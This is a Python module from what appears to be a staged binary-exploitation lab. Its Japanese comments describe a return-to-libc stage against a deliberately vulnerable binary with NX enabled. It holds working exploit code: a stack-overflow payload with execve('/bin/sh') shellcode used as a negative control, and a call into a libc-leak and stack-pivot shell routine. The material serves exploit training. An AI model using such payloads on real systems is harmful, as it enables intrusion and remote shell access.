"""NX 有効のまま libc へ落とす（Lv3）。

Lv2（ASLR のみ）と対になる段階。題材は `hello_vuln_nx` で、`pop_shell_nx()` が
`puts` で libc を漏らし、生 `read` で 2 段目を受けて `.bss` に pivot する。
実装の本体は `lv02_aslr.py` にあり、このモジュールはその経路だけを走らせる
（1段階1モジュールの規則に合わせて切り出した）。
"""
from .common import *

from . import marker as stage_marker
from .lv02_aslr import CMD, pop_shell_nx


def _control_nx_blocks_stack_shellcode() -> bool:
    """陰性対照: Lv2 と同じ `jmp rsp + スタック上のシェルコード` を `hello_vuln_nx` に送ると SIGSEGV (-11) で止まる（T349）。"""
    elf = ELF(binary("hello_vuln_nx"), checksec=False)
    jmp_rsp = elf.sym["gadget_jmp_rsp"]
    with context.local(arch="amd64", os="linux"):
        shellcode = asm(shellcraft.execve("/bin/sh", ["/bin/sh", "-c", CMD], 0))
    payload = flat_arch(b"A" * OFFSET, p64(jmp_rsp), shellcode)
    out, rc = send_and_collect(spawn("hello_vuln_nx", no_aslr=False), payload, timeout=5.0)
    blocked = rc == -11 and f"{stage_marker(2)} OK" not in out and f"{stage_marker(3)} OK" not in out
    log.info(f"[対照] NX 有効の hello_vuln_nx に jmp rsp + シェルコード -> rc={rc} (SIGSEGV=-11, blocked={blocked})")
    return blocked


def run() -> bool:
    if not _control_nx_blocks_stack_shellcode():
        log.failure("対照実験: NX 有効なのにスタック上のシェルコードが SIGSEGV (-11) で止まらなかった")
        return False
    return bool(pop_shell_nx())
